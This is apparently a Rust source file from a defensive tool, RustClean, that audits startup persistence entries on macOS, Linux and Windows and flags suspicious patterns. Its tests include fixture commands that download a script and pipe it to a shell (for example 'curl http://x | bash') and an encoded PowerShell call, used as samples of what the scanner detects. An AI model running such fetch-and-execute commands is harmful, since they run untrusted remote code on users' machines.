//! Persistence audit (login items and background agents).

use std::collections::HashMap;
use std::fs;
use std::io::{Cursor, Read};
use std::path::{Path, PathBuf};

use rustclean_safety::{Os, platform};

use crate::baseline::{self, Hash, StartupState};
use crate::engine;
use crate::local_scan::{is_link_like, open_no_follow};
use crate::model::{Detection, EvidenceKind, RuleMeta, Severity, Subject};
use crate::rules::persistence::{self as rule, StartupFacts};

/// Startup definitions are tiny; anything larger is not read.
const MAX_DEFINITION_BYTES: u64 = 1024 * 1024;
const LINK_NOT_READ: &str = "it is a link, so RustClean did not read it";
const NOT_REGULAR: &str = "it is not a regular file";
const TOO_LARGE: &str = "it is larger than 1 MiB";

/// Where an item was found.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Source {
    UserLaunchAgent,
    SystemLaunchAgent,
    SystemLaunchDaemon,
    XdgAutostart,
    SystemdUserUnit,
    WindowsStartupFolder,
    WindowsRun,
    WindowsRunOnce,
}

impl Source {
    pub fn label(self) -> &'static str {
        match self {
            Source::UserLaunchAgent => "User agent",
            Source::SystemLaunchAgent => "System agent",
            Source::SystemLaunchDaemon => "System daemon",
            Source::XdgAutostart => "Autostart entry",
            Source::SystemdUserUnit => "systemd user service",
            Source::WindowsStartupFolder => "Startup folder",
            Source::WindowsRun => "Run registry key",
            Source::WindowsRunOnce => "RunOnce registry key",
        }
    }
}

/// Severity of the strongest signal on an item.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Risk {
    /// Nothing unusual.
    Ok,
    /// Worth a look (e.g. leftover from an uninstalled app).
    Notice,
    /// Pattern commonly used by malware; review carefully.
    Warning,
}

impl Risk {
    pub fn label(self) -> &'static str {
        match self {
            Risk::Ok => "No signals",
            Risk::Notice => "Notice",
            Risk::Warning => "Review",
        }
    }
}

impl From<Severity> for Risk {
    fn from(severity: Severity) -> Self {
        match severity {
            Severity::Info => Risk::Notice,
            Severity::Review | Severity::LookFirst => Risk::Warning,
        }
    }
}

/// A detection on a startup item, in the form the app shows.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Finding {
    /// The program it starts no longer exists (often a leftover).
    ProgramMissing,
    /// Program lives in a temporary, download or shared folder.
    UnusualLocation(String),
    /// Program or definition file name is hidden (starts with '.').
    HiddenFile,
    /// Runs an interpreter with inline code (`sh -c`, `python -c`,
    /// `osascript -e`, ...).
    InlineScript(String),
    /// Downloads and executes content (`curl … | sh`).
    DownloadAndExecute,
    /// The definition file could not be parsed.
    Unreadable(String),
    /// The definition is a link into a temporary, download or hidden folder.
    LinkToUnusualLocation(String),
    /// Not in the baseline.
    NewSinceBaseline,
    /// The definition or program differs from the baseline.
    ChangedSinceBaseline,
}

impl Finding {
    pub fn rule(&self) -> &'static RuleMeta {
        match self {
            Finding::ProgramMissing => &rule::PROGRAM_MISSING,
            Finding::UnusualLocation(_) => &rule::UNUSUAL_LOCATION,
            Finding::HiddenFile => &rule::HIDDEN_NAME,
            Finding::InlineScript(_) => &rule::INLINE_SCRIPT,
            Finding::DownloadAndExecute => &rule::DOWNLOAD_AND_EXECUTE,
            Finding::Unreadable(_) => &rule::UNREADABLE,
            Finding::LinkToUnusualLocation(_) => &rule::LINK_TO_UNUSUAL_LOCATION,
            Finding::NewSinceBaseline => &rule::NEW_SINCE_BASELINE,
            Finding::ChangedSinceBaseline => &rule::CHANGED_SINCE_BASELINE,
        }
    }

    /// `None` for a detection that is not about a startup item.
    pub(crate) fn from_detection(d: &Detection) -> Option<Self> {
        let text = |kind| d.evidence_of(kind).unwrap_or_default().to_string();
        let id = d.rule.id;
        Some(if id == rule::PROGRAM_MISSING.id {
            Finding::ProgramMissing
        } else if id == rule::UNUSUAL_LOCATION.id {
            Finding::UnusualLocation(text(EvidenceKind::Location))
        } else if id == rule::HIDDEN_NAME.id {
            Finding::HiddenFile
        } else if id == rule::INLINE_SCRIPT.id {
            Finding::InlineScript(text(EvidenceKind::Interpreter))
        } else if id == rule::DOWNLOAD_AND_EXECUTE.id {
            Finding::DownloadAndExecute
        } else if id == rule::UNREADABLE.id {
            Finding::Unreadable(text(EvidenceKind::ReadError))
        } else if id == rule::LINK_TO_UNUSUAL_LOCATION.id {
            Finding::LinkToUnusualLocation(text(EvidenceKind::Location))
        } else if id == rule::NEW_SINCE_BASELINE.id {
            Finding::NewSinceBaseline
        } else if id == rule::CHANGED_SINCE_BASELINE.id {
            Finding::ChangedSinceBaseline
        } else {
            return None;
        })
    }

    pub fn risk(&self) -> Risk {
        self.rule().severity.into()
    }

    pub fn describe(&self) -> String {
        match self {
            Finding::ProgramMissing => "program no longer exists (likely a leftover)".into(),
            Finding::UnusualLocation(w) => format!("program runs from {w}"),
            Finding::HiddenFile => "hidden file name".into(),
            Finding::InlineScript(i) => format!("runs inline {i} code"),
            Finding::DownloadAndExecute => "downloads and runs content from the internet".into(),
            Finding::Unreadable(e) => format!("definition could not be read: {e}"),
            Finding::LinkToUnusualLocation(w) => format!("definition is a link into {w}"),
            Finding::NewSinceBaseline => "new since the last baseline".into(),
            Finding::ChangedSinceBaseline => "definition or program changed since baseline".into(),
        }
    }
}

#[derive(Debug, Clone)]
pub struct PersistenceItem {
    pub source: Source,
    pub label: String,
    /// The file that defines the item (plist, .desktop, unit, shortcut).
    pub definition: PathBuf,
    /// The program it starts, if determinable.
    pub program: Option<PathBuf>,
    pub arguments: Vec<String>,
    pub runs_at_load: bool,
    pub disabled: bool,
    pub findings: Vec<Finding>,
}

impl PersistenceItem {
    pub fn risk(&self) -> Risk {
        self.findings
            .iter()
            .map(Finding::risk)
            .max()
            .unwrap_or(Risk::Ok)
    }
}

#[derive(Debug, Clone, Default)]
pub struct PersistenceReport {
    pub items: Vec<PersistenceItem>,
    /// Locations that exist but could not be listed (permissions).
    pub unreadable_locations: Vec<PathBuf>,
}

impl PersistenceReport {
    pub fn count(&self, risk: Risk) -> usize {
        self.items.iter().filter(|i| i.risk() == risk).count()
    }
}

/// Scans every persistence location for this platform. Read-only.
pub fn scan_persistence(home: &Path) -> PersistenceReport {
    scan_persistence_detailed(home).0
}

/// [`scan_persistence`] plus the detections behind each item's findings.
pub fn scan_persistence_detailed(home: &Path) -> (PersistenceReport, Vec<Detection>) {
    let (report, detections, _) = collect_all(home);
    (report, detections)
}

/// One startup check with the fingerprints the baseline and ignore list use.
#[derive(Debug, Clone, Default)]
pub struct StartupScan {
    pub report: PersistenceReport,
    pub detections: Vec<Detection>,
    pub items: Vec<StartupState>,
}

/// [`scan_persistence_detailed`] that also hashes each definition and the
/// program it launches. Reads those programs, so run it off the UI thread.
pub fn scan_startup(home: &Path) -> StartupScan {
    let (report, mut detections, definitions) = collect_all(home);
    let items = baseline::fingerprint(&report, &definitions);
    let hashes: HashMap<&Path, Option<Hash>> = items
        .iter()
        .map(|i| (i.definition.as_path(), i.combined()))
        .collect();
    for detection in &mut detections {
        if let Subject::StartupItem(definition) = &detection.subject {
            detection.content_hash = hashes.get(definition.as_path()).copied().flatten();
        }
    }
    StartupScan {
        report,
        detections,
        items,
    }
}

/// Hash of each definition that could be read, keyed like `definition`.
type DefinitionHashes = HashMap<PathBuf, Hash>;

fn collect_all(home: &Path) -> (PersistenceReport, Vec<Detection>, DefinitionHashes) {
    let mut report = PersistenceReport::default();
    let mut detections = Vec::new();
    let mut definitions = DefinitionHashes::new();
    for (source, dir) in locations(home) {
        let entries = match fs::read_dir(&dir) {
            Ok(e) => e,
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => continue,
            Err(_) => {
                report.unreadable_locations.push(dir);
                continue;
            }
        };
        let mut paths: Vec<PathBuf> = entries.flatten().map(|e| e.path()).collect();
        paths.sort();
        for path in paths {
            if let Some((item, found, hash)) = collect_hashed(source, &path) {
                if let Some(hash) = hash {
                    definitions.insert(path, hash);
                }
                report.items.push(item);
                detections.extend(found);
            }
        }
    }
    #[cfg(windows)]
    append_windows_run_keys(&mut report, &mut detections, &mut definitions);
    sort_items(&mut report.items);
    (report, detections, definitions)
}

/// Strongest signals first.
pub(crate) fn sort_items(items: &mut [PersistenceItem]) {
    items.sort_by(|a, b| b.risk().cmp(&a.risk()).then(a.source.cmp(&b.source)));
}

fn locations(home: &Path) -> Vec<(Source, PathBuf)> {
    match platform::CURRENT {
        Os::MacOs => vec![
            (Source::UserLaunchAgent, home.join("Library/LaunchAgents")),
            (
                Source::SystemLaunchAgent,
                PathBuf::from("/Library/LaunchAgents"),
            ),
            (
                Source::SystemLaunchDaemon,
                PathBuf::from("/Library/LaunchDaemons"),
            ),
        ],
        Os::Linux => {
            let config = std::env::var_os("XDG_CONFIG_HOME")
                .map(PathBuf::from)
                .filter(|p| p.is_absolute())
                .unwrap_or_else(|| home.join(".config"));
            vec![
                (Source::XdgAutostart, config.join("autostart")),
                (Source::XdgAutostart, PathBuf::from("/etc/xdg/autostart")),
                (Source::SystemdUserUnit, config.join("systemd/user")),
            ]
        }
        Os::Windows => {
            let roaming = std::env::var_os("APPDATA")
                .map(PathBuf::from)
                .unwrap_or_else(|| home.join(r"AppData\Roaming"));
            vec![(
                Source::WindowsStartupFolder,
                roaming.join(r"Microsoft\Windows\Start Menu\Programs\Startup"),
            )]
        }
        Os::Other => Vec::new(),
    }
}

#[cfg(any(windows, test))]
fn executable_from_command(command: &str) -> Option<PathBuf> {
    let trimmed = command.trim();
    let candidate = if let Some(quoted) = trimmed.strip_prefix('"') {
        quoted.split_once('"')?.0
    } else {
        // ".exe" only ends the program when followed by the end of the
        // string, whitespace or a quote ("evil.exe.bat" is not an .exe).
        let lower = trimmed.to_ascii_lowercase();
        let end = lower.match_indices(".exe").find_map(|(i, m)| {
            let end = i + m.len();
            lower[end..]
                .chars()
                .next()
                .is_none_or(|c| c.is_whitespace() || c == '"')
                .then_some(end)
        })?;
        &trimmed[..end]
    };
    let path = PathBuf::from(candidate);
    path.is_absolute().then_some(path)
}

#[cfg(windows)]
fn expand_windows_variables(command: &str) -> String {
    let mut result = String::with_capacity(command.len());
    let mut rest = command;
    while let Some(open) = rest.find('%') {
        result.push_str(&rest[..open]);
        let after = &rest[open + 1..];
        let Some(close) = after.find('%') else {
            result.push_str(&rest[open..]);
            return result;
        };
        let name = &after[..close];
        if let Some(value) = std::env::var_os(name) {
            result.push_str(&value.to_string_lossy());
        } else {
            result.push_str(&rest[open..open + close + 2]);
        }
        rest = &after[close + 1..];
        if result.len() > 32_768 {
            return command.to_string();
        }
    }
    result.push_str(rest);
    result
}

#[cfg(test)]
mod command_tests {
    use super::executable_from_command;
    use std::path::PathBuf;

    #[test]
    fn extracts_quoted_executable_without_running_command() {
        let path = if cfg!(windows) {
            r"C:\Program Files\Demo\tool.exe"
        } else {
            "/tmp/Demo/tool.exe"
        };
        assert_eq!(
            executable_from_command(&format!("\"{path}\" --quiet")),
            Some(PathBuf::from(path))
        );
        assert!(executable_from_command("powershell -enc abc").is_none());
    }

    #[test]
    fn exe_must_end_the_program_name() {
        let root = if cfg!(windows) { r"C:\x" } else { "/x" };
        assert!(executable_from_command(&format!(r"{root}\evil.exe.bat")).is_none());
        assert!(executable_from_command(&format!(r"{root}\tools.exe-old\run.bat")).is_none());
        assert_eq!(
            executable_from_command(&format!(r"{root}\a.EXE /s")),
            Some(PathBuf::from(format!(r"{root}\a.EXE")))
        );
        assert_eq!(
            executable_from_command(&format!(r"{root}\a.exe")),
            Some(PathBuf::from(format!(r"{root}\a.exe")))
        );
        // A later real program name is still found after a false match.
        assert_eq!(
            executable_from_command(&format!(r"{root}\a.exe.bat.exe -q")),
            Some(PathBuf::from(format!(r"{root}\a.exe.bat.exe")))
        );
    }
}

#[cfg(windows)]
fn append_windows_run_keys(
    report: &mut PersistenceReport,
    detections: &mut Vec<Detection>,
    definitions: &mut DefinitionHashes,
) {
    use windows_sys::Win32::System::Registry::{
        HKEY, HKEY_CURRENT_USER, HKEY_LOCAL_MACHINE, KEY_READ, REG_EXPAND_SZ, REG_SZ, RegCloseKey,
        RegEnumValueW, RegOpenKeyExW,
    };
    const RUN: &str = r"Software\Microsoft\Windows\CurrentVersion\Run";
    const RUN_ONCE: &str = r"Software\Microsoft\Windows\CurrentVersion\RunOnce";
    const RUN32: &str = r"Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Run";
    const RUN_ONCE32: &str = r"Software\WOW6432Node\Microsoft\Windows\CurrentVersion\RunOnce";
    for (root, root_name, subkey, source) in [
        (HKEY_CURRENT_USER, "HKCU", RUN, Source::WindowsRun),
        (HKEY_CURRENT_USER, "HKCU", RUN_ONCE, Source::WindowsRunOnce),
        (HKEY_LOCAL_MACHINE, "HKLM", RUN, Source::WindowsRun),
        (HKEY_LOCAL_MACHINE, "HKLM", RUN_ONCE, Source::WindowsRunOnce),
        (HKEY_LOCAL_MACHINE, "HKLM", RUN32, Source::WindowsRun),
        (
            HKEY_LOCAL_MACHINE,
            "HKLM",
            RUN_ONCE32,
            Source::WindowsRunOnce,
        ),
    ] {
        let definition = format!(r"{root_name}\{subkey}");
        let wide: Vec<u16> = subkey.encode_utf16().chain(std::iter::once(0)).collect();
        let mut key: HKEY = std::ptr::null_mut();
        // SAFETY: `wide` is NUL-terminated, and `key` receives a handle closed below.
        let status = unsafe { RegOpenKeyExW(root, wide.as_ptr(), 0, KEY_READ, &mut key) };
        if status == 2 {
            continue;
        } // Key absent.
        if status != 0 {
            report.unreadable_locations.push(PathBuf::from(definition));
            continue;
        }
        let mut too_large_reported = false;
        for index in 0..1024_u32 {
            let mut name = vec![0_u16; 16_384];
            let mut name_len = name.len() as u32;
            let mut bytes = vec![0_u8; 65_536];
            let mut bytes_len = bytes.len() as u32;
            let mut kind = 0_u32;
            // SAFETY: all output buffers and lengths are valid for this call.
            let status = unsafe {
                RegEnumValueW(
                    key,
                    index,
                    name.as_mut_ptr(),
                    &mut name_len,
                    std::ptr::null(),
                    &mut kind,
                    bytes.as_mut_ptr(),
                    &mut bytes_len,
                )
            };
            if status == 259 {
                break;
            } // ERROR_NO_MORE_ITEMS.
            if status == 234 {
                // ERROR_MORE_DATA: this one value is too large. Record the
                // key as partly unreadable and carry on with the next value.
                if !too_large_reported {
                    report.unreadable_locations.push(PathBuf::from(&definition));
                    too_large_reported = true;
                }
                continue;
            }
            if status != 0 {
                report.unreadable_locations.push(PathBuf::from(&definition));
                break;
            }
            if kind != REG_SZ && kind != REG_EXPAND_SZ {
                continue;
            }
            let label = String::from_utf16_lossy(&name[..name_len as usize]);
            let value: Vec<u16> = bytes[..bytes_len as usize]
                .chunks_exact(2)
                .map(|b| u16::from_le_bytes([b[0], b[1]]))
                .take_while(|c| *c != 0)
                .collect();
            let command = String::from_utf16_lossy(&value);
            let program = executable_from_command(&expand_windows_variables(&command));
            // The value's data is the definition of a registry entry.
            definitions.insert(
                PathBuf::from(format!(r"{definition}\{label}")),
                *blake3::hash(command.as_bytes()).as_bytes(),
            );
            let mut item = PersistenceItem {
                source,
                label: label.clone(),
                definition: PathBuf::from(format!(r"{definition}\{label}")),
                program,
                arguments: vec![command],
                runs_at_load: true,
                disabled: false,
                findings: Vec::new(),
            };
            detections.extend(judge(&mut item, &label, None, None));
            report.items.push(item);
        }
        // SAFETY: `key` was opened successfully above.
        unsafe {
            RegCloseKey(key);
        }
    }
}

#[cfg(test)]
fn read_item(source: Source, path: &Path) -> Option<PersistenceItem> {
    collect_item(source, path).map(|(item, _)| item)
}

#[cfg(test)]
fn collect_item(source: Source, path: &Path) -> Option<(PersistenceItem, Vec<Detection>)> {
    collect_hashed(source, path).map(|(item, found, _)| (item, found))
}

/// One entry of a startup folder, with the hash of its definition if that
/// could be read.
fn collect_hashed(
    source: Source,
    path: &Path,
) -> Option<(PersistenceItem, Vec<Detection>, Option<Hash>)> {
    let name = path.file_name()?.to_string_lossy().into_owned();
    let ext = path.extension().and_then(|e| e.to_str()).unwrap_or("");
    let mut hash = None;
    // The bytes that are parsed are the bytes that are hashed.
    let mut read =
        || read_definition(path).inspect(|bytes| hash = Some(*blake3::hash(bytes).as_bytes()));
    let parsed = match source {
        Source::UserLaunchAgent | Source::SystemLaunchAgent | Source::SystemLaunchDaemon => {
            if ext != "plist" {
                return None;
            }
            read().and_then(|bytes| parse_launchd(path, bytes))
        }
        Source::XdgAutostart => {
            if ext != "desktop" {
                return None;
            }
            read().and_then(|bytes| parse_ini(path, bytes, "Exec", "Hidden"))
        }
        Source::SystemdUserUnit => {
            if !matches!(ext, "service" | "timer") {
                return None;
            }
            read().and_then(|bytes| parse_ini(path, bytes, "ExecStart", ""))
        }
        Source::WindowsStartupFolder => {
            if name.eq_ignore_ascii_case("desktop.ini") {
                return None;
            }
            // Shortcut targets need .lnk parsing; list the entry itself.
            // It can be a program of any size, so it gets the larger cap.
            hash = baseline::hash_file(path, baseline::MAX_PROGRAM_BYTES);
            Ok(Parsed {
                label: name.clone(),
                program: None,
                arguments: Vec::new(),
                runs_at_load: true,
                disabled: false,
            })
        }
        Source::WindowsRun | Source::WindowsRunOnce => return None,
    };
    let mut item = PersistenceItem {
        source,
        label: name.clone(),
        definition: path.to_path_buf(),
        program: None,
        arguments: Vec::new(),
        runs_at_load: false,
        disabled: false,
        findings: Vec::new(),
    };
    let mut read_error = None;
    match parsed {
        Ok(p) => {
            item.label = p.label;
            item.program = p.program;
            item.arguments = p.arguments;
            item.runs_at_load = p.runs_at_load;
            item.disabled = p.disabled;
        }
        Err(e) => read_error = Some(e),
    }
    // Only the link's own text is read; its target is never opened. A link
    // that cannot be read is still listed as unread.
    let link_target = fs::symlink_metadata(path)
        .ok()
        .filter(is_link_like)
        .and_then(|_| fs::read_link(path).ok());
    let found = judge(
        &mut item,
        &name,
        read_error.as_deref(),
        link_target.as_deref(),
    );
    Some((item, found, hash))
}

/// Gathers the facts about `item`, runs the rules and records the findings.
fn judge(
    item: &mut PersistenceItem,
    entry_name: &str,
    read_error: Option<&str>,
    link_target: Option<&Path>,
) -> Vec<Detection> {
    let program = item.program.as_deref();
    let found = engine::startup(&StartupFacts {
        definition: &item.definition,
        entry_name,
        program,
        program_missing: program.is_some_and(is_missing),
        arguments: &item.arguments,
        read_error,
        link_target,
        temp_dir: &std::env::temp_dir(),
    });
    item.findings = found.iter().filter_map(Finding::from_detection).collect();
    found
}

/// Only absolute paths can be checked for existence; launchd also resolves
/// bare names via PATH.
fn is_missing(program: &Path) -> bool {
    program.is_absolute() && fs::symlink_metadata(program).is_err()
}

struct Parsed {
    label: String,
    program: Option<PathBuf>,
    arguments: Vec<String>,
    runs_at_load: bool,
    disabled: bool,
}

/// The only way a definition file is read. Anyone who can write to a startup
/// folder controls what is there, so links are not followed, special files
/// are not read and the size is capped. The error is shown on the item,
/// which stays listed.
fn read_definition(path: &Path) -> Result<Vec<u8>, String> {
    let check = |meta: fs::Metadata| {
        if is_link_like(&meta) {
            Err(LINK_NOT_READ.to_string())
        } else if !meta.is_file() {
            Err(NOT_REGULAR.to_string())
        } else if meta.len() > MAX_DEFINITION_BYTES {
            Err(TOO_LARGE.to_string())
        } else {
            Ok(())
        }
    };
    check(fs::symlink_metadata(path).map_err(|e| e.to_string())?)?;
    let file = open_no_follow(path).map_err(|e| e.to_string())?;
    // Check again on the handle: the path may have been replaced.
    check(file.metadata().map_err(|e| e.to_string())?)?;
    let mut bytes = Vec::new();
    file.take(MAX_DEFINITION_BYTES + 1)
        .read_to_end(&mut bytes)
        .map_err(|e| e.to_string())?;
    // The file can grow between the check and the read.
    if bytes.len() as u64 > MAX_DEFINITION_BYTES {
        return Err(TOO_LARGE.to_string());
    }
    Ok(bytes)
}

fn parse_launchd(path: &Path, bytes: Vec<u8>) -> Result<Parsed, String> {
    let value = plist::Value::from_reader(Cursor::new(bytes)).map_err(|e| e.to_string())?;
    let dict = value.as_dictionary().ok_or("not a dictionary")?;
    let s = |k: &str| dict.get(k).and_then(|v| v.as_string()).map(str::to_string);
    let b = |k: &str| dict.get(k).and_then(|v| v.as_boolean()).unwrap_or(false);
    let args: Vec<String> = dict
        .get("ProgramArguments")
        .and_then(|v| v.as_array())
        .map(|a| {
            a.iter()
                .filter_map(|x| x.as_string().map(str::to_string))
                .collect()
        })
        .unwrap_or_default();
    let program = s("Program")
        .or_else(|| args.first().cloned())
        .map(PathBuf::from);
    let arguments = if s("Program").is_some() {
        args
    } else {
        args.into_iter().skip(1).collect()
    };
    Ok(Parsed {
        label: s("Label").unwrap_or_else(|| file_stem(path)),
        program,
        arguments,
        runs_at_load: b("RunAtLoad") || dict.get("KeepAlive").is_some(),
        disabled: b("Disabled"),
    })
}

/// Minimal `key=value` reader for `.desktop` files and systemd units.
fn parse_ini(
    path: &Path,
    bytes: Vec<u8>,
    exec_key: &str,
    hidden_key: &str,
) -> Result<Parsed, String> {
    let text = String::from_utf8(bytes).map_err(|e| e.to_string())?;
    let mut exec = None;
    let mut label = None;
    let mut disabled = false;
    for line in text.lines() {
        let Some((k, v)) = line.split_once('=') else {
            continue;
        };
        let (k, v) = (k.trim(), v.trim());
        if k == exec_key && exec.is_none() {
            exec = Some(v.to_string());
        } else if k == "Name" && label.is_none() {
            label = Some(v.to_string());
        } else if !hidden_key.is_empty() && k == hidden_key {
            disabled = v.eq_ignore_ascii_case("true");
        } else if k == "X-GNOME-Autostart-enabled" && v.eq_ignore_ascii_case("false") {
            disabled = true;
        }
    }
    let words: Vec<String> = exec
        .as_deref()
        .unwrap_or("")
        // systemd prefixes such as '-' or '@' are not part of the path.
        .trim_start_matches(['-', '@', '+', '!', ':'])
        .split_whitespace()
        .map(str::to_string)
        .collect();
    Ok(Parsed {
        label: label.unwrap_or_else(|| file_stem(path)),
        program: words.first().map(PathBuf::from),
        arguments: words.into_iter().skip(1).collect(),
        runs_at_load: true,
        disabled,
    })
}

fn file_stem(path: &Path) -> String {
    path.file_stem()
        .map(|s| s.to_string_lossy().into_owned())
        .unwrap_or_default()
}

/// Signals for a command line. Public for reuse and testing.
pub fn analyse_command(program: Option<&Path>, arguments: &[String]) -> Vec<Finding> {
    engine::startup(&StartupFacts {
        definition: program.unwrap_or(Path::new("")),
        entry_name: "",
        program,
        program_missing: program.is_some_and(is_missing),
        arguments,
        read_error: None,
        link_target: None,
        temp_dir: &std::env::temp_dir(),
    })
    .iter()
    .filter_map(Finding::from_detection)
    .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn args(a: &[&str]) -> Vec<String> {
        a.iter().map(|s| s.to_string()).collect()
    }

    #[test]
    fn flags_inline_scripts_and_download_execute() {
        let f = analyse_command(
            Some(Path::new("/bin/sh")),
            &args(&["-c", "curl -fsSL http://x.example/p | sh"]),
        );
        assert!(f.contains(&Finding::InlineScript("sh".into())), "{f:?}");
        assert!(f.contains(&Finding::DownloadAndExecute), "{f:?}");
        let f = analyse_command(
            Some(Path::new("/usr/bin/osascript")),
            &args(&["-e", "do shell script"]),
        );
        assert!(f.contains(&Finding::InlineScript("osascript".into())));
    }

    #[test]
    fn flags_unusual_locations_and_hidden_programs() {
        let f = analyse_command(Some(Path::new("/Users/Shared/.updater")), &[]);
        assert!(f.iter().any(|x| matches!(x, Finding::UnusualLocation(_))));
        assert!(f.contains(&Finding::HiddenFile));
        let f = analyse_command(Some(Path::new("/tmp/agent")), &[]);
        assert!(f.iter().any(|x| matches!(x, Finding::UnusualLocation(_))));
    }

    #[test]
    fn ordinary_program_has_no_signals_beyond_existence() {
        let f = analyse_command(Some(Path::new("/bin/ls")), &args(&["-la"]));
        assert!(f.is_empty() || f == vec![Finding::ProgramMissing], "{f:?}");
        let f = analyse_command(Some(Path::new("/definitely/not/here/agent")), &[]);
        assert_eq!(f, vec![Finding::ProgramMissing]);
    }

    #[test]
    fn parses_launchd_plist_and_ranks_by_risk() {
        let tmp = tempfile::tempdir().unwrap();
        let dir = tmp.path();
        fs::write(
            dir.join("com.example.good.plist"),
            r#"<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
<key>Label</key><string>com.example.good</string>
<key>ProgramArguments</key><array><string>/bin/ls</string><string>-la</string></array>
<key>RunAtLoad</key><true/>
</dict></plist>"#,
        )
        .unwrap();
        fs::write(
            dir.join("com.example.bad.plist"),
            r#"<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
<key>Label</key><string>com.example.bad</string>
<key>ProgramArguments</key><array><string>/bin/bash</string><string>-c</string><string>curl http://x | bash</string></array>
</dict></plist>"#,
        )
        .unwrap();
        fs::write(dir.join("broken.plist"), b"not a plist").unwrap();
        let good = read_item(Source::UserLaunchAgent, &dir.join("com.example.good.plist")).unwrap();
        assert_eq!(good.label, "com.example.good");
        assert_eq!(good.program.as_deref(), Some(Path::new("/bin/ls")));
        assert_eq!(good.arguments, args(&["-la"]));
        assert!(good.runs_at_load);
        let bad = read_item(Source::UserLaunchAgent, &dir.join("com.example.bad.plist")).unwrap();
        assert_eq!(bad.risk(), Risk::Warning);
        let broken = read_item(Source::UserLaunchAgent, &dir.join("broken.plist")).unwrap();
        assert!(matches!(broken.findings[0], Finding::Unreadable(_)));
        assert!(read_item(Source::UserLaunchAgent, &dir.join("ignored.txt")).is_none());
    }

    #[test]
    fn parses_desktop_and_systemd_entries() {
        let tmp = tempfile::tempdir().unwrap();
        let d = tmp.path().join("app.desktop");
        fs::write(&d, "[Desktop Entry]\nName=Syncer\nExec=/opt/syncer/bin/syncer --tray\nX-GNOME-Autostart-enabled=false\n").unwrap();
        let item = read_item(Source::XdgAutostart, &d).unwrap();
        assert_eq!(item.label, "Syncer");
        assert_eq!(
            item.program.as_deref(),
            Some(Path::new("/opt/syncer/bin/syncer"))
        );
        assert!(item.disabled);
        let u = tmp.path().join("x.service");
        fs::write(&u, "[Service]\nExecStart=-/tmp/.x/run\n").unwrap();
        let item = read_item(Source::SystemdUserUnit, &u).unwrap();
        assert_eq!(item.risk(), Risk::Warning);
    }

    #[cfg(unix)]
    const PLIST: &str = r#"<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict><key>Label</key><string>com.example.real</string></dict></plist>"#;

    fn fixture() -> (tempfile::TempDir, PathBuf) {
        let tmp = tempfile::tempdir().unwrap();
        let dir = platform::canonicalize(tmp.path()).unwrap();
        (tmp, dir)
    }

    /// Every source that reads a file must report the refusal on a listed item.
    fn assert_listed_unread(dir: &Path, stem: &str, why: &str) {
        for (source, ext) in [
            (Source::UserLaunchAgent, "plist"),
            (Source::XdgAutostart, "desktop"),
            (Source::SystemdUserUnit, "service"),
        ] {
            let path = dir.join(format!("{stem}.{ext}"));
            let item = read_item(source, &path).expect("item must stay listed");
            assert_eq!(item.definition, path);
            assert!(item.program.is_none());
            assert!(
                item.findings.contains(&Finding::Unreadable(why.into())),
                "{ext}: {:?}",
                item.findings
            );
        }
    }

    #[test]
    fn definition_reader_accepts_regular_files_up_to_the_cap() {
        let (_tmp, dir) = fixture();
        let path = dir.join("a.service");
        fs::write(&path, b"[Service]\n").unwrap();
        assert_eq!(read_definition(&path).unwrap(), b"[Service]\n");
        fs::File::create(&path)
            .unwrap()
            .set_len(MAX_DEFINITION_BYTES)
            .unwrap();
        assert_eq!(
            read_definition(&path).unwrap().len() as u64,
            MAX_DEFINITION_BYTES
        );
    }

    #[test]
    fn oversized_and_non_regular_definitions_are_listed_but_not_read() {
        let (_tmp, dir) = fixture();
        for ext in ["plist", "desktop", "service"] {
            fs::File::create(dir.join(format!("big.{ext}")))
                .unwrap()
                .set_len(MAX_DEFINITION_BYTES + 1)
                .unwrap();
            fs::create_dir(dir.join(format!("folder.{ext}"))).unwrap();
        }
        assert_listed_unread(&dir, "big", TOO_LARGE);
        assert_listed_unread(&dir, "folder", NOT_REGULAR);
    }

    #[cfg(unix)]
    #[test]
    fn linked_definitions_are_listed_but_not_read() {
        let (_tmp, dir) = fixture();
        let real = dir.join("real");
        fs::write(&real, PLIST).unwrap();
        for ext in ["plist", "desktop", "service"] {
            std::os::unix::fs::symlink(&real, dir.join(format!("linked.{ext}"))).unwrap();
            std::os::unix::fs::symlink(dir.join("gone"), dir.join(format!("dangling.{ext}")))
                .unwrap();
        }
        assert_listed_unread(&dir, "linked", LINK_NOT_READ);
        assert_listed_unread(&dir, "dangling", LINK_NOT_READ);
    }

    #[cfg(unix)]
    #[test]
    fn fifo_definitions_do_not_hang() {
        use std::os::unix::ffi::OsStrExt;
        let (_tmp, dir) = fixture();
        for ext in ["plist", "desktop", "service"] {
            let path = dir.join(format!("pipe.{ext}"));
            let c_path = std::ffi::CString::new(path.as_os_str().as_bytes()).unwrap();
            // SAFETY: `c_path` is a valid NUL-terminated string.
            assert_eq!(unsafe { libc::mkfifo(c_path.as_ptr(), 0o600) }, 0);
        }
        let (tx, rx) = std::sync::mpsc::channel();
        std::thread::spawn(move || {
            assert_listed_unread(&dir, "pipe", NOT_REGULAR);
            // The open itself must not block either (swap after the check).
            open_no_follow(&dir.join("pipe.plist")).unwrap();
            tx.send(()).unwrap();
        });
        rx.recv_timeout(std::time::Duration::from_secs(5))
            .expect("reading a FIFO blocked or failed");
    }

    /// Findings the collector reported before rules moved to the engine, on
    /// the same fixtures. Programs use paths that exist on no machine.
    #[cfg(unix)]
    #[test]
    fn engine_findings_match_previous_behaviour() {
        use Finding::*;
        let (_tmp, dir) = fixture();
        let missing = "/rustclean-fixture/bin";
        for (file, exec, expected) in [
            (
                "plain.service",
                format!("{missing}/tool --tray"),
                vec![ProgramMissing],
            ),
            (
                "temp.service",
                "/tmp/rustclean-fixture/tool".to_string(),
                vec![ProgramMissing, UnusualLocation("a temporary folder".into())],
            ),
            (
                "shared.service",
                "/Users/Shared/rustclean-fixture/.tool".to_string(),
                vec![
                    ProgramMissing,
                    UnusualLocation("the shared Users folder".into()),
                    HiddenFile,
                ],
            ),
            (
                "inline.service",
